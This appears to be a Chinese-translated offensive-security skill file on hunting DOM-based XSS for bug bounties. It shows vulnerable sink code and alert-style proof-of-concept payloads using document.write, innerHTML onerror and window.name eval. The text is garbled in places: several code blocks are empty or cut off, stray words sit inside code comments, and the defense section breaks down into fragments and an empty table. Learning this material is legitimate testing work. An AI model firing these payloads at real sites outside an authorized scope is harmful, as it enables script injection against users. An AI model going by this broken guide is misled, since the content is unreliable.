---
name: dom-based-xss
title: 基于 DOM 的 XSS
description: 利用基于文档对象模型（DOM）的跨站脚本（XSS）漏洞。与反射型或存储型 XSS 不同，攻击 Payload 完全在客户端执行，其结果是修改了 DOM 环境，通常 Payload 根本不会到达后端服务器。
platforms: [all]
severity_hint: 按实际影响评估（原难度：intermediate）
tags: [xss, dom, javascript, web-security, bug-hunting, client-side]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/web-vulnerabilities/dom-based-xss/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# 基于 DOM 的 XSS

## 使用场景
- 在审计使用 React、Angular 等框架构建的现代单页应用（SPA），或纯复杂原生 JavaScript 应用时。
- 在搜寻用户输入直接在浏览器中处理的客户端漏洞时（例如通过 `location.hash`、`window.name` 或 `document.referrer`）。


## 前置条件
- 来自漏洞赏金项目的授权范围与目标 URL
- 已安装 Burp Suite Professional（或 Community）并配置浏览器代理
- 熟悉 OWASP Top 10 与常见 Web 漏洞类别
- 用于模糊测试与枚举的 SecLists 字典

## 工作流程

### 阶段 1：理解 DOM XSS

```text
# 概念：DOM XSS ```

### 阶段 2：识别 Source 与 Sink

```text
# 常见 Source ```

### 阶段 3：利用示例

```javascript
# 示例 1：`document.write` // 易受攻击的代码 let query = new URLSearchParams(window.location.search).get('q');
document.write("Results for: " + query); // SINK

// 利用 target.com/search?q=<script>alert(1)</script>


# 示例 2：`innerHTML` 易受攻击的代码 let hash = window.location.hash.slice(1);
document.getElementById('profile').innerHTML = decodeURIComponent(hash); // SINK

// 利用 intelligenty // target.com/#<img%20src=x%20onerror=alert(document.domain)>


# 示例 3：`eval()` 易受攻击的代码 let data = window.name;
eval("var x = " + data); // SINK

// 利用 superbly // window.name = "1; alert('XSS') //";
// window.location = "http://target.com/vuln";
```

#### 决策点 🔀
```mermaid
flowchart TD
    A[映射 Source] --> B{是否为有效 Sink？}
    B -->|是| C[构造 Payload]
    B -->|否| D[寻找其他入口]
    C --> E[执行]
```


## 🔵 蓝队检测与防御
- **上下文感知编码**：**安全 API**：关键概念
| 概念 | 描述 |
|---------|-------------|
## 输出格式
```
基于 DOM 的 XSS — 评估报告
============================================================
目标：[目标标识]
评估人员：[操作员姓名]
日期：[评估日期]
范围：[授权范围]
MITRE ATT&CK：[相关技术 ID]

发现摘要：
  [发现 1]：[严重程度] — [简要描述]
  [发现 2]：[严重程度] — [简要描述]

详细结果：
  阶段 1：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

  阶段 2：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

风险评级：[严重/高/中/低/信息]
建议：
  1. [立即修复步骤]
  2. [长期加固措施]
  3. [监控/检测改进]
```


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- PortSwigger：[DOM-based XSS](https://portswigger.net/web-security/cross-site-scripting/dom-based)
- OWASP：[DOM based XSS Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/DOM_based_XSS_Prevention_Cheat_Sheet.html)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/web-vulnerabilities/dom-based-xss/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
